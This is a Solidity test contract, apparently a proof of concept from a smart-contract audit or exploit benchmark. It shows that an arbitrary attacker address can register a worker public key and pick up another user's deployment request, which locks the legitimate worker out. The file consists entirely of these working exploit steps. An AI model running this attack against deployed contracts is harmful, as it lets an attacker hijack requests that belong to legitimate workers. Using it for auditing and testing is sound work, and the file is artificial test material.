// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    uint256 private nonce;

    function _createDeploymentRequest() private returns (bytes32 proj, bytes32 req) {
        nonce++;
        proj = keccak256(abi.encodePacked("proj", nonce));
        address user = address(uint160(0x2222 + nonce));
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(proj, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        address worker = address(0x1111);
        _attacker(attacker);

        // Legit worker registers a public key
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Request A: legit worker picks up successfully (probe before)
        (bytes32 projA, bytes32 reqA) = _createDeploymentRequest();
        bytes memory dataA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA);
        vm.prank(worker);
        (bool okBefore, ) = _probe("workerSubmit", address(blueprint), dataA);
        assertTrue(okBefore, "legit submit before failed");

        // Request B: fresh request in Issued status
        (bytes32 projB, bytes32 reqB) = _createDeploymentRequest();

        // Attacker registers arbitrary public key and picks up request B
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        blueprint.submitDeploymentRequest(projB, reqB);
        vm.stopPrank();

        // Legit worker tries to pick up request B -> reverts (already picked)
        bytes memory dataB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB);
        vm.prank(worker);
        (bool okAfter, ) = _probe("workerSubmit", address(blueprint), dataB);
        assertFalse(okAfter, "legit submit after should revert");
    }
}
